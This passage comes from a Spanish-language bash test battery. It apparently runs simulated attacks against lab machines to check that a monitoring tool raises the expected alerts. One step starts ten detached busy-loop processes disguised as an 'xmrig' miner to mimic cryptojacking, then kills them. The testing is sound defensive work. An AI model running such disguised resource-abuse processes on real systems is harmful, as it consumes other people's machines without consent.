  web_atacada $e "$obj" U7 U8 U9
  # U10 y U12. Lo mismo, con la web en un contenedor (ADR 0024).
  t_volumen=$(subir_al_volumen "$obj")
  contenedor_atacado $e "$obj" U10
  volumen_atacado $e "$obj" U12 "$t_volumen"

  # U6. Un minero (T1496): 10 procesos que gastan CPU; aviso urgente cuando la media de 15 minutos pasa del umbral.
  t0=$(ahora_en "$obj")
  # shellcheck disable=SC2016 # se expande en la máquina objetivo
  con_clave "$atq" "$obj" 'for i in 1 2 3 4 5 6 7 8 9 10; do setsid nohup bash -c "exec -a xmrig-prueba python3 -c \"while True: pass\"" >/dev/null 2>&1 </dev/null & done'
  local espera=$ESPERA
  ESPERA=$ESPERA_MINERO
  aviso $e U6 T1496 "Minero: 10 procesos al 100 % de CPU" "$obj" "$t0" urgente "La CPU lleva 15 minutos"
  ESPERA=$espera
  como_root "$obj" <<<'pkill -u victima'
}

comprobar_cola "$DEBIAN" lab-debian $#
comprobar_cola "$UBUNTU" lab-ubuntu $#
echo "Batería $RUN · resultados en $INFORME"
printf 'escenario\tid\ttecnica\tataque\tesperado\tresultado\tsegundos\tevidencia\n' >"$INFORME"
for escenario in "$@"; do
  "$escenario"
done
# R16: ningún mensaje de la batería puede llevar una IP.
for ip in "$DEBIAN" "$UBUNTU"; do
  con_ip=$(como_atalaya "$ip" mensajes 0 | awk -F'\t' '$5 == 1' | wc -l)
  [ "$con_ip" -eq 0 ] || apuntar todos R16 - "Ningún mensaje lleva una IP" "0 mensajes con IP" FALLO "-" "$con_ip con IP"
done
echo "== Resumen"
cut -f6 "$INFORME" | tail -n +2 | sort | uniq -c
! grep -q $'\tFALLO\t' "$INFORME"
